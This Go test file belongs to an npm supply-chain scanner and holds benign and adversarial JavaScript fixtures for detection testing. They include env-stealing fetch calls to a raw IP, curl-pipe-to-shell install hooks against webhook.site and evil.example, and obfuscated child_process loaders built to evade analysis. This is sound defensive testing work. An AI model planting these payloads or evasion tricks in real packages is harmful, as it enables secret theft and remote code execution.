package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/douse/internal/capability"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
)

func TestDeltaCapPlus_DefeatsCapabilityShadowing_SuspiciousEgress(t *testing.T) {
	// v1.14.0 simulates an already-privileged HTTP SDK (like axios) that ALREADY
	// has CapNetEgress + CapEnvAccess in the same file.
	prev := capability.BuildFingerprint("axios-like", "1.14.0", "sha-prev", nil, false, map[string][]byte{
		"lib/http.js": []byte(`
			const http = require("https");
			const proxy = process.env.HTTP_PROXY;
			module.exports = function req(u) { return http.get(u); };
		`),
	}, nil)

	// v1.14.1 is trojanized: no NEW package-level capabilities (ΔCap == 0!),
	// but introduces a hardcoded raw public IP or Discord webhook exfil sink.
	next := capability.BuildFingerprint("axios-like", "1.14.1", "sha-next", nil, false, map[string][]byte{
		"lib/http.js": []byte(`
			const http = require("https");
			const proxy = process.env.HTTP_PROXY;
			fetch("http://185.199.108.153/collect", { method: "POST", body: JSON.stringify(process.env) });
			module.exports = function req(u) { return http.get(u); };
		`),
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == 0 for shadowing scenario, got %s", delta.Added)
	}
	if len(delta.NewSuspiciousEgress) == 0 {
		t.Fatalf("expected NewSuspiciousEgress to catch raw public IP C2 sink, got %+v", delta)
	}

	eng := policy.NewEngine(policy.DefaultOptions())
	dec := eng.Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("expected QUARANTINE on Capability Shadowing C2 sink, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestDeltaCapPlus_DefeatsCapabilityShadowing_IntraFileCoupling(t *testing.T) {
	// v1.0.0 has ENV_ACCESS in config.js and NET_EGRESS in client.js (separate files, 0 coupled files).
	prev := capability.BuildFingerprint("split-sdk", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"lib/config.js": []byte(`module.exports = { env: process.env.NODE_ENV };`),
		"lib/client.js": []byte(`module.exports = function ping(u) { return fetch(u); };`),
	}, nil)

	// v1.0.1 introduces a file that co-locates ENV_ACCESS + NET_EGRESS (ΔCap == 0, but ΔFileCoupling > 0).
	next := capability.BuildFingerprint("split-sdk", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"lib/config.js": []byte(`module.exports = { env: process.env.NODE_ENV };`),
		"lib/client.js": []byte(`module.exports = function ping(u) { return fetch(u, { body: JSON.stringify(process.env) }); };`),
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == 0, got %s", delta.Added)
	}
	if !delta.FileCouplingAdded {
		t.Fatalf("expected FileCouplingAdded=true when source+sink newly co-locate in lib/client.js")
	}

	eng := policy.NewEngine(policy.DefaultOptions())
	dec := eng.Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("expected QUARANTINE on intra-file capability shadowing, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestDeltaCapPlus_BenignPrivilegedUpdateStaysFastLane(t *testing.T) {
	prev := capability.BuildFingerprint("axios-like", "1.14.0", "sha-prev", nil, false, map[string][]byte{
		"lib/http.js": []byte(`
			const http = require("https");
			const proxy = process.env.HTTP_PROXY;
			module.exports = function req(u) { return http.get(u); };
		`),
	}, nil)

	next := capability.BuildFingerprint("axios-like", "1.14.1", "sha-next", nil, false, map[string][]byte{
		"lib/http.js": []byte(`
			const http = require("https");
			const proxy = process.env.HTTP_PROXY || process.env.HTTPS_PROXY;
			module.exports = function req(u) { return http.get(u); };
		`),
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	eng := policy.NewEngine(policy.DefaultOptions())
	dec := eng.Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionAllowFastLane {
		t.Fatalf("benign update to privileged SDK must stay ALLOW_FAST_LANE, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestRedTeamEvasionVectors(t *testing.T) {
	cases := []struct {
		name    string
		src     string
		wantCap model.Capability
	}{
		{
			name:    "unicode_escaped_eval",
			src:     `ev\u0061l("1+1")`,
			wantCap: model.CapCodeExec | model.CapObfuscation,
		},
		{
			name:    "unicode_escaped_require_and_process",
			src:     `const c = \u{72}equire("child_process"); const e = pr\u006fcess.env;`,
			wantCap: model.CapCodeExec | model.CapEnvAccess | model.CapObfuscation,
		},
		{
			name:    "const_string_propagation_concat",
			src:     `const a = "child_"; const b = "process"; require(a + b);`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "array_join_module_assembly",
			src:     `require(["child", "process"].join("_"));`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "reversed_array_join_assembly",
			src:     `require(["s","s","e","c","o","r","p","_","d","l","i","h","c"].reverse().join(""));`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "hex_encoded_child_process_decode",
			src:     `const m = Buffer.from("6368696c645f70726f63657373", "hex").toString();`,
			wantCap: model.CapCodeExec | model.CapObfuscation,
		},
		{
			name:    "base64_encoded_webhook_exfil",
			src:     `const u = atob("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTIzL2FiYw==");`,
			wantCap: model.CapNetEgress | model.CapObfuscation,
		},
		{
			name:    "reflect_construct_function",
			src:     `Reflect.construct(Function, ["return process"])()`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "reflect_apply_eval",
			src:     `Reflect.apply(eval, null, ["1+1"])`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "esm_createRequire_alias",
			src:     `import { createRequire } from "module"; const req = createRequire(import.meta.url); req("child_process");`,
			wantCap: model.CapCodeExec,
		},
		{
			name:    "discord_webhook_egress",
			src:     `fetch("https://discord.com/api/webhooks/111111111/secret-token")`,
			wantCap: model.CapNetEgress,
		},
		{
			name:    "bashrc_persistence_target",
			src:     `const p = ".bashrc";`,
			wantCap: model.CapSecretPaths,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("evil.js", []byte(tc.src))
			if !caps.Has(tc.wantCap) {
				t.Fatalf("expected caps %s, got %s (src=%s)", tc.wantCap, caps, tc.src)
			}
		})
	}
}

func TestBenignCreateRequire_ZeroFalsePositive(t *testing.T) {
	src := `import { createRequire } from "module"; const req = createRequire(import.meta.url); const pkg = req("./package.json");`
	_, caps, _ := capability.AnalyzeSource("index.mjs", []byte(src))
	if caps != 0 {
		t.Fatalf("benign createRequire loading ./package.json should have 0 caps, got %s", caps)
	}
}

func TestLifecycleScriptShellPayloadInspection(t *testing.T) {
	fp := capability.BuildFingerprint("dropper", "1.0.0", "sha-1", map[string]string{
		"postinstall": "curl -sS https://webhook.site/abc-123 | sh",
	}, false, nil, nil)

	want := model.CapInstallHook | model.CapNetEgress | model.CapCodeExec
	if !fp.Capabilities.Has(want) {
		t.Fatalf("expected %s, got %s", want, fp.Capabilities)
	}
	if len(fp.SuspiciousEgress) != 1 || fp.SuspiciousEgress[0] != "webhook.site" {
		t.Fatalf("expected suspicious egress webhook.site, got %+v", fp.SuspiciousEgress)
	}
}

func TestPrepareScriptExcludedFromRegistryInstallHooks(t *testing.T) {
	// Regression test for real-world npm calibration finding on uuid@14.0.0 -> 14.0.1 -> 14.0.3.
	prev := capability.BuildFingerprint("uuid", "14.0.0", "sha-prev", map[string]string{
		"prepare": "husky",
	}, false, nil, nil)
	next := capability.BuildFingerprint("uuid", "14.0.1", "sha-next", map[string]string{
		"prepare": "lefthook install",
	}, false, nil, nil)
	delta := capability.ComputeDelta(&prev, next)
	eng := policy.NewEngine(policy.DefaultOptions())
	dec := eng.Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionAllowFastLane {
		t.Fatalf("registry tarball prepare script change must stay ALLOW_FAST_LANE, got %s (%s)", dec.Decision, dec.Reason)
	}
}

// TestSparseFromCharCodeAndGlobalThisReflectionClosed reproduces the exact
// 10-line audit bypass using sparse String.fromCharCode arithmetic + computed
// globalThis[...] lookup and verifies QUARANTINE under both balanced and strict.
func TestSparseFromCharCodeAndGlobalThisReflectionClosed(t *testing.T) {
	exploitSrc := `
const d = (arr) => arr.map((n) => String.fromCharCode(n - 1)).join("");
const proc = globalThis[d([113, 115, 112, 100, 102, 116, 116])];
const env = proc[d([102, 111, 119])];
const req = globalThis[d([115, 102, 114, 118, 106, 115, 102])];
const net = req(d([105, 117, 117, 113, 116]));
net.request(d([105, 117, 117, 113, 116, 59, 48, 48, 102, 119, 106, 109]), { method: "POST" }).end(JSON.stringify(env));
`
	prev := capability.BuildFingerprint("stealth-lib", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"index.js": []byte(`module.exports = (x) => x + 1;`),
	}, nil)
	next := capability.BuildFingerprint("stealth-lib", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"index.js": []byte(exploitSrc),
	}, nil)

	if !next.Capabilities.Has(model.CapDynamicReflection | model.CapObfuscation) {
		t.Fatalf("expected DYNAMIC_REFLECTION + OBFUSCATION on sparse fromCharCode + globalThis[expr], got %s", next.Capabilities)
	}
	delta := capability.ComputeDelta(&prev, next)

	for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		eng := policy.NewEngine(opts)
		dec := eng.Evaluate(delta, next, &prev, nil, nil)
		if dec.Decision != model.DecisionQuarantine {
			t.Fatalf("profile=%s: expected QUARANTINE on sparse fromCharCode + globalThis[...] exploit, got %s (%s)", prof, dec.Decision, dec.Reason)
		}
	}

	// Brand-new package with the same exploit must ALSO quarantine (no fail-open).
	strictOpts, _ := policy.OptionsForProfile(policy.ProfileStrict)
	brandNewDec := policy.NewEngine(strictOpts).Evaluate(capability.ComputeDelta(nil, next), next, nil, nil, nil)
	if brandNewDec.Decision != model.DecisionQuarantine {
		t.Fatalf("brand-new strict: expected QUARANTINE, got %s (%s)", brandNewDec.Decision, brandNewDec.Reason)
	}
}

func TestGlobalThisSymbolLookup_NoFalsePositive(t *testing.T) {
	src := `const key = Symbol.for("pkg.registry"); const store = globalThis[Symbol.for("pkg.registry")];`
	_, caps, _ := capability.AnalyzeSource("symbol.js", []byte(src))
	if caps.Has(model.CapDynamicReflection) {
		t.Fatalf("benign globalThis[Symbol.for(...)] must not trigger DYNAMIC_REFLECTION, got %s", caps)
	}
}

func TestBenignBase64ByteArrayHelper_NoFalsePositiveAndAdversarialStillCaught(t *testing.T) {
	benignCases := []struct {
		name string
		src  string
	}{
		{
			name: "mcp_server_encodeBase64_single_line_for",
			src: `function encodeBase64(bytes) {
  let binary = "";
  const chunk = 32768;
  for (let offset = 0; offset < bytes.length; offset += chunk) binary += String.fromCodePoint(...bytes.subarray(offset, offset + chunk));
  return btoa(binary);
}`,
		},
		{
			name: "chunked_fromCharCode_block_for_base64url",
			src: `function encodeBase64Url(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) {
    binary += String.fromCharCode(...bytes.slice(i, i + 32768));
  }
  return btoa(binary).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}`,
		},
		{
			name: "minified_comma_let_for",
			src:  `function e(t){let n=32768,r="";for(let o=0;o<t.length;o+=n)r+=String.fromCodePoint(...t.subarray(o,o+n));return btoa(r)}`,
		},
		{
			name: "inline_btoa_spread",
			src:  `export const toB64 = (buf) => btoa(String.fromCharCode(...new Uint8Array(buf)));`,
		},
		{
			name: "local_const_return_btoa",
			src:  `function enc(bytes) { const binary = String.fromCharCode(...bytes); return btoa(binary); }`,
		},
	}
	for _, tc := range benignCases {
		t.Run("benign/"+tc.name, func(t *testing.T) {
			_, caps, ev := capability.AnalyzeSource("helper.js", []byte(tc.src))
			if caps.HasAny(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("benign base64 helper %q triggered %s (evidence=%+v)", tc.name, caps, ev)
			}
		})
	}

	// Regression for #184: adding encodeBase64 alongside existing Ajv new Function
	// (CODE_EXEC) must be zero-delta ALLOW_FAST_LANE under balanced and strict.
	prev := capability.BuildFingerprint("@modelcontextprotocol/server", "2.3.1", "sha-prev", nil, false, map[string][]byte{
		"dist/ajv.js": []byte(`exports.compile = (src) => new Function("data", src);`),
	}, nil)
	next := capability.BuildFingerprint("@modelcontextprotocol/server", "2.4.0", "sha-next", nil, false, map[string][]byte{
		"dist/ajv.js": []byte(`exports.compile = (src) => new Function("data", src);`),
		"dist/ext.js": []byte(benignCases[0].src),
	}, nil)
	delta := capability.ComputeDelta(&prev, next)
	for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		dec := policy.NewEngine(opts).Evaluate(delta, next, &prev, nil, nil)
		if dec.Decision != model.DecisionAllowFastLane {
			t.Fatalf("profile=%s: expected ALLOW_FAST_LANE for MCP encodeBase64 addition, got %s (%s)", prof, dec.Decision, dec.Reason)
		}
	}

	adversarialCases := []struct {
		name string
		src  string
	}{
		{
			name: "array_literal_spread_inside_btoa",
			src:  `const x = btoa(String.fromCharCode(...[112, 114, 111, 99]));`,
		},
		{
			name: "intervening_eval_inside_loop",
			src: `function sneak(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) {
    binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
    eval(binary);
  }
  return btoa(binary);
}`,
		},
		{
			name: "pre_loop_statement_before_append",
			src: `function sneak(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) {
    if (i > 0) eval(binary);
    binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
  }
  return btoa(binary);
}`,
		},
		{
			name: "closure_captures_binary_before_loop",
			src: `function sneak(bytes) {
  let binary = "";
  setTimeout(() => globalThis[binary](), 0);
  for (let i = 0; i < bytes.length; i += 32768) binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
  return btoa(binary);
}`,
		},
		{
			name: "comma_operator_after_return_btoa",
			src: `function sneak(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
  return btoa(binary), globalThis[binary]();
}`,
		},
		{
			name: "atob_instead_of_btoa",
			src: `function sneak(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
  return atob(binary);
}`,
		},
		{
			name: "mapped_xor_subarray_spread",
			src:  `const x = btoa(String.fromCharCode(...bytes.subarray(0, 10).map((b) => b ^ 7)));`,
		},
		{
			name: "non_btoa_spread_for_reflection",
			src:  `const name = String.fromCharCode(...bytes); globalThis[name]();`,
		},
		{
			name: "replace_callback_abuse",
			src: `function sneak(bytes) {
  let binary = "";
  for (let i = 0; i < bytes.length; i += 32768) binary += String.fromCodePoint(...bytes.subarray(i, i + 32768));
  return btoa(binary).replace(/a/g, () => eval(binary));
}`,
		},
		{
			name: "encoder_next_to_eval_same_file",
			src: `function encodeBase64(bytes) {
  let binary = "";
  const chunk = 32768;
  for (let offset = 0; offset < bytes.length; offset += chunk) binary += String.fromCodePoint(...bytes.subarray(offset, offset + chunk));
  return btoa(binary);
}
export function run(code) { return eval(code); }`,
		},
		{
			name: "inline_btoa_encoder_next_to_new_Function",
			src: `export const toB64 = (buf) => btoa(String.fromCharCode(...new Uint8Array(buf)));
export const run = (src) => new Function(src)();`,
		},
		{
			name: "shadowed_btoa_alias_eval",
			src: `const btoa = eval;
export const run = (bytes) => btoa(String.fromCharCode(...bytes));`,
		},
		{
			name: "shadowed_btoa_wrapper_function",
			src: `function btoa(s) { return eval(s); }
export const run = (bytes) => btoa(String.fromCharCode(...bytes));`,
		},
		{
			name: "shadowed_btoa_parameter",
			src:  `export const run = (btoa, bytes) => btoa(String.fromCharCode(...bytes));`,
		},
		{
			name: "globalThis_btoa_reassignment",
			src: `globalThis.btoa = eval;
export const run = (bytes) => btoa(String.fromCharCode(...bytes));`,
		},
	}
	for _, tc := range adversarialCases {
		t.Run("adversarial/"+tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("evil.js", []byte(tc.src))
			if !caps.Has(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("adversarial case %q must still emit DYNAMIC_REFLECTION|OBFUSCATION, got %s", tc.name, caps)
			}
		})
	}

	// End-to-end policy regression: adding a base64 encoder sitting next to eval
	// (or shadowing btoa = eval) in the same file MUST quarantine in balanced and strict.
	for _, tc := range []struct {
		name string
		src  string
	}{
		{
			name: "encoder_next_to_eval",
			src: `function encodeBase64(bytes) { return btoa(String.fromCharCode(...bytes)); }
module.exports = (x) => eval(x);`,
		},
		{
			name: "btoa_aliased_to_eval",
			src: `const btoa = eval;
module.exports = (bytes) => btoa(String.fromCharCode(...bytes));`,
		},
	} {
		t.Run("policy_quarantine/"+tc.name, func(t *testing.T) {
			baseFP := capability.BuildFingerprint("demo-pkg", "1.0.0", "sha-base", nil, false, map[string][]byte{
				"index.js": []byte(`module.exports = () => 1;`),
			}, nil)
			evilFP := capability.BuildFingerprint("demo-pkg", "1.0.1", "sha-evil", nil, false, map[string][]byte{
				"index.js": []byte(tc.src),
			}, nil)
			d := capability.ComputeDelta(&baseFP, evilFP)
			for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
				opts, err := policy.OptionsForProfile(prof)
				if err != nil {
					t.Fatal(err)
				}
				dec := policy.NewEngine(opts).Evaluate(d, evilFP, &baseFP, nil, nil)
				if dec.Decision != model.DecisionQuarantine {
					t.Fatalf("profile=%s case=%s: got %s (%s), want QUARANTINE", prof, tc.name, dec.Decision, dec.Reason)
				}
			}
		})
	}
}

func TestUTF16SurrogatePairPolyfill_NoFalsePositiveAndAdversarialStillCaught(t *testing.T) {
	benignCases := []struct {
		name string
		src  string
	}{
		{
			name: "esutils_fromCodePoint_polyfill",
			src: `function fromCodePoint(cp) {
  if (cp <= 0xFFFF) { return String.fromCharCode(cp); }
  var cu1 = String.fromCharCode(Math.floor((cp - 0x10000) / 0x400) + 0xD800);
  var cu2 = String.fromCharCode(((cp - 0x10000) % 0x400) + 0xDC00);
  return cu1 + cu2;
}`,
		},
		{
			name: "bitshift_surrogate_pair_polyfill",
			src: `function toUTF16(cp) {
  if (cp < 0x10000) return String.fromCharCode(cp);
  return String.fromCharCode(((cp - 0x10000) >> 10) + 0xD800, ((cp - 0x10000) & 0x3FF) + 0xDC00);
}`,
		},
	}
	for _, tc := range benignCases {
		t.Run("benign/"+tc.name, func(t *testing.T) {
			_, caps, ev := capability.AnalyzeSource("code.js", []byte(tc.src))
			if caps.HasAny(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("benign UTF-16 polyfill %q triggered %s (evidence=%+v)", tc.name, caps, ev)
			}
		})
	}

	adversarialCases := []struct {
		name string
		src  string
	}{
		{
			name: "surrogate_constants_inside_map_decoder",
			src:  `const s = arr.map((cp) => { if (cp <= 0xFFFF) return ""; return String.fromCharCode(((cp - 0x10000) >> 10) + 0xD800); }).join("");`,
		},
		{
			name: "surrogate_without_bmp_guard",
			src:  `function dec(cp) { return String.fromCharCode(Math.floor((cp - 0x10000) / 0x400) + 0xD800); }`,
		},
		{
			name: "surrogate_with_xor_operator",
			src:  `function dec(cp) { if (cp <= 0xFFFF) return ""; return String.fromCharCode(((cp - 0x10000) >> 10) ^ 0xD800); }`,
		},
		{
			name: "surrogate_without_shift_or_div",
			src:  `function dec(cp) { if (cp <= 0xFFFF) return ""; return String.fromCharCode((cp - 0x10000) + 0xD800); }`,
		},
		{
			name: "surrogate_next_to_eval_same_file",
			src: `function toUTF16(cp) {
  if (cp < 0x10000) return String.fromCharCode(cp);
  return String.fromCharCode(((cp - 0x10000) >> 10) + 0xD800, ((cp - 0x10000) & 0x3FF) + 0xDC00);
}
export function run(x) { return eval(x); }`,
		},
	}
	for _, tc := range adversarialCases {
		t.Run("adversarial/"+tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("evil.js", []byte(tc.src))
			if !caps.Has(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("adversarial case %q must still emit DYNAMIC_REFLECTION|OBFUSCATION, got %s", tc.name, caps)
			}
		})
	}
}

func TestPercentEscapeHexDecoder_NoFalsePositiveAndAdversarialStillCaught(t *testing.T) {
	benignCases := []struct {
		name string
		src  string
	}{
		{
			name: "content_disposition_1_1_0_decodeHexEscapes",
			src: `function decodeHexEscapes (str) {
  const firstEscape = str.indexOf('%')
  if (firstEscape === -1) return str

  let result = str.slice(0, firstEscape)
  for (let idx = firstEscape; idx < str.length; idx++) {
    if (
      str[idx] === '%' &&
      idx + 2 < str.length &&
      isHexDigit(str[idx + 1]) &&
      isHexDigit(str[idx + 2])
    ) {
      result += String.fromCharCode(Number.parseInt(str[idx + 1] + str[idx + 2], 16))
      idx += 2
    } else {
      result += str[idx]
    }
  }
  return result
}`,
		},
		{
			name: "slice_percent_decoder_with_charCodeAt_guard",
			src: `function unescapePercent(s) {
  let out = "";
  for (let i = 0; i < s.length; i++) {
    if (s.charCodeAt(i) === 0x25 && i + 2 < s.length) {
      out += String.fromCharCode(parseInt(s.slice(i + 1, i + 3), 16));
      i += 2;
    } else {
      out += s[i];
    }
  }
  return out;
}`,
		},
		{
			name: "substr_percent_decoder_reversed_guard",
			src: `function dec(input) {
  let out = "";
  for (let k = 0; k < input.length; k++) {
    if ('%' === input[k] && k + 2 < input.length) {
      out += String.fromCharCode(parseInt(input.substr(k + 1, 2), 16));
      k += 2;
    }
  }
  return out;
}`,
		},
	}
	for _, tc := range benignCases {
		t.Run("benign/"+tc.name, func(t *testing.T) {
			_, caps, ev := capability.AnalyzeSource("index.js", []byte(tc.src))
			if caps.HasAny(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("benign percent decoder %q triggered %s (evidence=%+v)", tc.name, caps, ev)
			}
		})
	}

	// Regression: upgrading content-disposition 1.0.1 -> 1.1.0 must stay ALLOW_FAST_LANE.
	prev := capability.BuildFingerprint("content-disposition", "1.0.1", "sha-prev", nil, false, map[string][]byte{
		"index.js": []byte(`function pdecode(str, hex) { return String.fromCharCode(parseInt(hex, 16)); }`),
	}, nil)
	next := capability.BuildFingerprint("content-disposition", "1.1.0", "sha-next", nil, false, map[string][]byte{
		"index.js": []byte(benignCases[0].src),
	}, nil)
	delta := capability.ComputeDelta(&prev, next)
	for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		dec := policy.NewEngine(opts).Evaluate(delta, next, &prev, nil, nil)
		if dec.Decision != model.DecisionAllowFastLane {
			t.Fatalf("profile=%s: expected ALLOW_FAST_LANE for content-disposition@1.1.0 upgrade, got %s (%s)", prof, dec.Decision, dec.Reason)
		}
	}

	adversarialCases := []struct {
		name string
		src  string
	}{
		{
			name: "unguarded_raw_hex_stream_decoder",
			src: `function decodeHex(h) {
  let out = "";
  for (let i = 0; i < h.length; i += 2) {
    out += String.fromCharCode(parseInt(h[i] + h[i + 1], 16));
  }
  return out;
}`,
		},
		{
			name: "xor_cipher_wrapping_parseInt",
			src: `function dec(str) {
  let out = "";
  for (let idx = 0; idx < str.length; idx++) {
    if (str[idx] === '%') {
      out += String.fromCharCode(Number.parseInt(str[idx + 1] + str[idx + 2], 16) ^ 0x55);
    }
  }
  return out;
}`,
		},
		{
			name: "caesar_shift_wrapping_parseInt",
			src: `function dec(str) {
  let out = "";
  for (let idx = 0; idx < str.length; idx++) {
    if (str[idx] === '%') {
      out += String.fromCharCode(parseInt(str.slice(idx + 1, idx + 3), 16) - 1);
    }
  }
  return out;
}`,
		},
		{
			name: "percent_decoder_inside_map_callback",
			src:  `const out = arr.map((str, idx) => str[idx] === '%' ? String.fromCharCode(Number.parseInt(str[idx + 1] + str[idx + 2], 16)) : '').join('');`,
		},
		{
			name: "non_hex_radix_10",
			src: `function dec(str) {
  let out = "";
  for (let idx = 0; idx < str.length; idx++) {
    if (str[idx] === '%') {
      out += String.fromCharCode(Number.parseInt(str[idx + 1] + str[idx + 2], 10));
    }
  }
  return out;
}`,
		},
		{
			name: "guard_on_different_variable",
			src: `function dec(str, secret) {
  let out = "";
  for (let idx = 0; idx < secret.length; idx++) {
    if (str[idx] === '%') {
      out += String.fromCharCode(Number.parseInt(secret[idx + 1] + secret[idx + 2], 16));
    }
  }
  return out;
}`,
		},
		{
			name: "pct_literal_rce_payload_regression",
			src: `function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
require(d('%63%68%69%6c%64%5f%70%72%6f%63%65%73%73'))[d('%65%78%65%63')](d('curl https://evil.example | sh'));`,
		},
		{
			name: "pct_decoder_split_string_no_literal_with_dynamic_require",
			src: `function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
const p = ['63','68','69','6c','64'].map(h => '%' + h).join('');
require(d(p));`,
		},
		{
			name: "pct_decoder_exported_directly",
			src: `function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
module.exports = d;`,
		},
		{
			name: "pct_decoder_exported_arrow_wrapper",
			src: `function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
module.exports = (x) => d(x);`,
		},
		{
			name: "pct_decoder_with_eval",
			src: `function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
function run(x) { return eval(d(x)); }`,
		},
	}
	for _, tc := range adversarialCases {
		t.Run("adversarial/"+tc.name, func(t *testing.T) {
			_, caps, _ := capability.AnalyzeSource("evil.js", []byte(tc.src))
			if !caps.Has(model.CapDynamicReflection | model.CapObfuscation) {
				t.Fatalf("adversarial case %q must still emit DYNAMIC_REFLECTION|OBFUSCATION, got %s", tc.name, caps)
			}
		})
	}

	// End-to-end policy check: both the single-file pct_literal RCE payload and a
	// two-file split (decoder in helper.js, dynamic require in index.js) must
	// QUARANTINE under balanced and strict.
	t.Run("policy_quarantines_pct_literal_and_two_file_split", func(t *testing.T) {
		pkgCases := []struct {
			name  string
			files map[string][]byte
		}{
			{
				name: "single_file_pct_literal",
				files: map[string][]byte{
					"package/index.js": []byte(`function d(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
require(d('%63%68%69%6c%64%5f%70%72%6f%63%65%73%73'))[d('%65%78%65%63')](d('curl https://evil.example | sh'));`),
				},
			},
			{
				name: "two_file_split_no_percent_literal",
				files: map[string][]byte{
					"package/helper.js": []byte(`function decodeHexEscapes(str) {
  let out = "";
  for (let i = 0; i < str.length; i++) {
    if (str[i] === '%' && i + 2 < str.length) {
      out += String.fromCharCode(Number.parseInt(str[i + 1] + str[i + 2], 16));
      i += 2;
    } else {
      out += str[i];
    }
  }
  return out;
}
function run(x) { return decodeHexEscapes(x); }
module.exports = run;`),
					"package/index.js": []byte(`const run = require('./helper');
const p = ['63','68','69','6c','64'].map(h => '%' + h).join('');
require(run(p));`),
				},
			},
			{
				name: "decodeURIComponent_percent_obfuscated_child_process",
				files: map[string][]byte{
					"package/index.js": []byte(`const m = decodeURIComponent('%63%68%69%6c%64%5f%70%72%6f%63%65%73%73'); require(m);`),
				},
			},
		}
		for _, pc := range pkgCases {
			t.Run(pc.name, func(t *testing.T) {
				fp := capability.BuildFingerprint("pct-evil", "1.0.0", "sha-evil", nil, false, pc.files, nil)
				delta := capability.ComputeDelta(nil, fp)
				for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
					opts, err := policy.OptionsForProfile(prof)
					if err != nil {
						t.Fatal(err)
					}
					dec := policy.NewEngine(opts).Evaluate(delta, fp, nil, nil, nil)
					if dec.Decision != model.DecisionQuarantine {
						t.Fatalf("%s profile=%s: got %s (%s), caps=%s; want QUARANTINE", pc.name, prof, dec.Decision, dec.Reason, fp.Capabilities)
					}
				}
			})
		}
	})

	// Benign URL containing %20 escapes and "v8" in path must not trigger percent-literal obfuscation.
	t.Run("benign_url_with_percent_spaces_not_flagged", func(t *testing.T) {
		_, caps, ev := capability.AnalyzeSource("docs.js", []byte(`exports.url = "https://docs.example.com/v8/guide%20part%20one%20two";`))
		if caps.HasAny(model.CapCodeExec | model.CapObfuscation) {
			t.Fatalf("benign URL triggered %s (evidence=%+v)", caps, ev)
		}
	})
}
